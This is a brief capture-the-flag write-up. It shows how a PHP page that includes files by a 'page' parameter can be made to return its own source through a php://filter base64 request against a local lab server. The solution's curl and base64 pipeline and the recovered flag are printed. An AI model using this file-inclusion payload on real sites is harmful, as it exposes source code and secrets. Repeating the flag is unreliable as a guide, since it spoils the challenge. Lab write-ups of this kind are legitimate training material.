# holly picture house

The programme page is included as code, so its comments never reach the page.
Reading it as a stream instead of evaluating it exposes the source.

1. Open the programme. The music cue is not in the text.
2. Read the file through a filter:

```
GET /?page=php://filter/convert.base64-encode/resource=programme.php
```

3. Base64-decode the response:

```
curl -s "http://127.0.0.1:1000/?page=php://filter/convert.base64-encode/resource=programme.php" \
  | sed -n '/<main>/,/<\/main>/p' | sed '1d;$d' | tr -d ' \n' | base64 -d
```

![filter](images/07a-filter-response.png)
![decoded](images/07b-decoded-source.png)

Flag: `PAI26{5n0wf4ll_w4l7z}`
